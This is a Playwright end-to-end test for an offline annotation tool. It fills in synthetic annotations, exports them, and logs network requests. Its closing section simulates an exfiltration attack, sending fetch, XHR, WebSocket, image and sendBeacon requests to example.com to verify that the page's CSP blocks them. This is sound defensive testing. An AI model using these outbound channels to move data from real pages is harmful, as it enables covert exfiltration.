// P2-B offline annotator: browser end-to-end test on synthetic fixtures (driven by run_p2b_annotator_e2e.py).
const { chromium } = require("playwright");
const path = require("path"), fs = require("fs");
(async () => {
  const [tool, dir] = process.argv.slice(2);
  const fx = JSON.parse(fs.readFileSync(path.join(dir, "fixtures.json")));
  const browser = await chromium.launch();
  const page = await browser.newPage({ acceptDownloads: true, viewport: { width: 1400, height: 900 } });
  const requests = [];
  page.on("request", r => { if (!r.url().startsWith("file:") && !r.url().startsWith("blob:") && !r.url().startsWith("data:")) requests.push(r.url()); });
  const errors = []; page.on("pageerror", e => errors.push(String(e)));
  await page.goto("file://" + tool);
  // export must be refused without a valid participant id
  await page.click("#exportBtn");
  const pidRefusal = await page.textContent("#msg");
  await page.fill("#pid", "P2B-K7M4QR");
  // ---- Phase 1
  await page.setInputFiles("#manifestFile", path.join(dir, "manifest.json"));
  await page.setInputFiles("#imageFiles", fx.images.map(f => path.join(dir, f)).concat([path.join(dir, fx.tampered)]));
  await page.waitForFunction(() => document.getElementById("msg").textContent.includes("verified"));
  const status = await page.textContent("#msg");
  const cv = await page.$("#cv"); let bb = await cv.boundingBox();
  const drag = async (b, w, h) => { bb = await cv.boundingBox(); const sx = bb.width / w, sy = bb.height / h;
    await page.mouse.move(bb.x + b[0] * sx, bb.y + b[1] * sy); await page.mouse.down();
    await page.mouse.move(bb.x + b[2] * sx, bb.y + b[3] * sy, { steps: 4 }); await page.mouse.up(); };
  for (const [k, im] of fx.phase1.entries()) {
    for (const o of im.objects) {
      await drag(o.box, im.width, im.height);
      await page.selectOption("#kind", o.kind);
      if (o.kind === "coco" || o.kind === "household") await page.selectOption("#valueSel", o.value);
      if (o.kind === "other") await page.fill("#valueText", o.value);
      for (const f of o.flags) await page.check(`[data-flag=${f}]`);
    }
    await page.selectOption("#scene", im.scene);
    if (im.exhaustive) await page.check("#exhaustive");
    if (k === 0) await page.screenshot({ path: path.join(dir, "phase1.png") });
    if (k < fx.phase1.length - 1) await page.click("#nextBtn");
  }
  let dl = page.waitForEvent("download"); await page.click("#exportBtn"); await (await dl).saveAs(path.join(dir, "out_phase1.json"));
  // ---- Phase 2
  await page.selectOption("#mode", "phase2");
  await page.fill("#pid", "P2B-K7M4QR");
  await page.setInputFiles("#reviewFile", path.join(dir, "review.json"));
  for (const lab of fx.phase2) {
    if (lab.box) await drag(lab.box, lab.width, lab.height);
    await page.click(`button[data-cat=${lab.category}]`);
  }
  await page.screenshot({ path: path.join(dir, "phase2.png") });
  dl = page.waitForEvent("download"); await page.click("#exportBtn"); await (await dl).saveAs(path.join(dir, "out_phase2.json"));
  // ---- active attack: in-page network attempts must be blocked by the CSP before transmission
  const blocked = [], answered = [];
  page.on("requestfailed", r => { if (!/^(file|blob|data):/.test(r.url())) blocked.push([r.url(), r.failure() && r.failure().errorText]); });
  page.on("response", r => { if (!/^(file|blob|data):/.test(r.url())) answered.push(r.url()); });
  const attackRequests = requests.length;
  await page.evaluate(async () => {
    try { await fetch("https://example.com/a"); } catch (e) {}
    try { const x = new XMLHttpRequest(); x.open("GET", "https://example.com/b"); x.send(); } catch (e) {}
    try { new WebSocket("wss://example.com/c"); } catch (e) {}
    const i = new Image(); i.src = "https://example.com/d.png";
    try { navigator.sendBeacon("https://example.com/e", "x"); } catch (e) {}
    await new Promise(r => setTimeout(r, 2500));
  });
  const attack = { attempted_request_events: requests.slice(attackRequests), blocked, answered };
  requests.length = attackRequests;            // workflow-phase requests are reported separately (must be zero)
  fs.writeFileSync(path.join(dir, "browser_report.json"), JSON.stringify({ status, requests, errors, pidRefusal, attack }));
  await browser.close();
})().catch(e => { console.error(e); process.exit(1); });
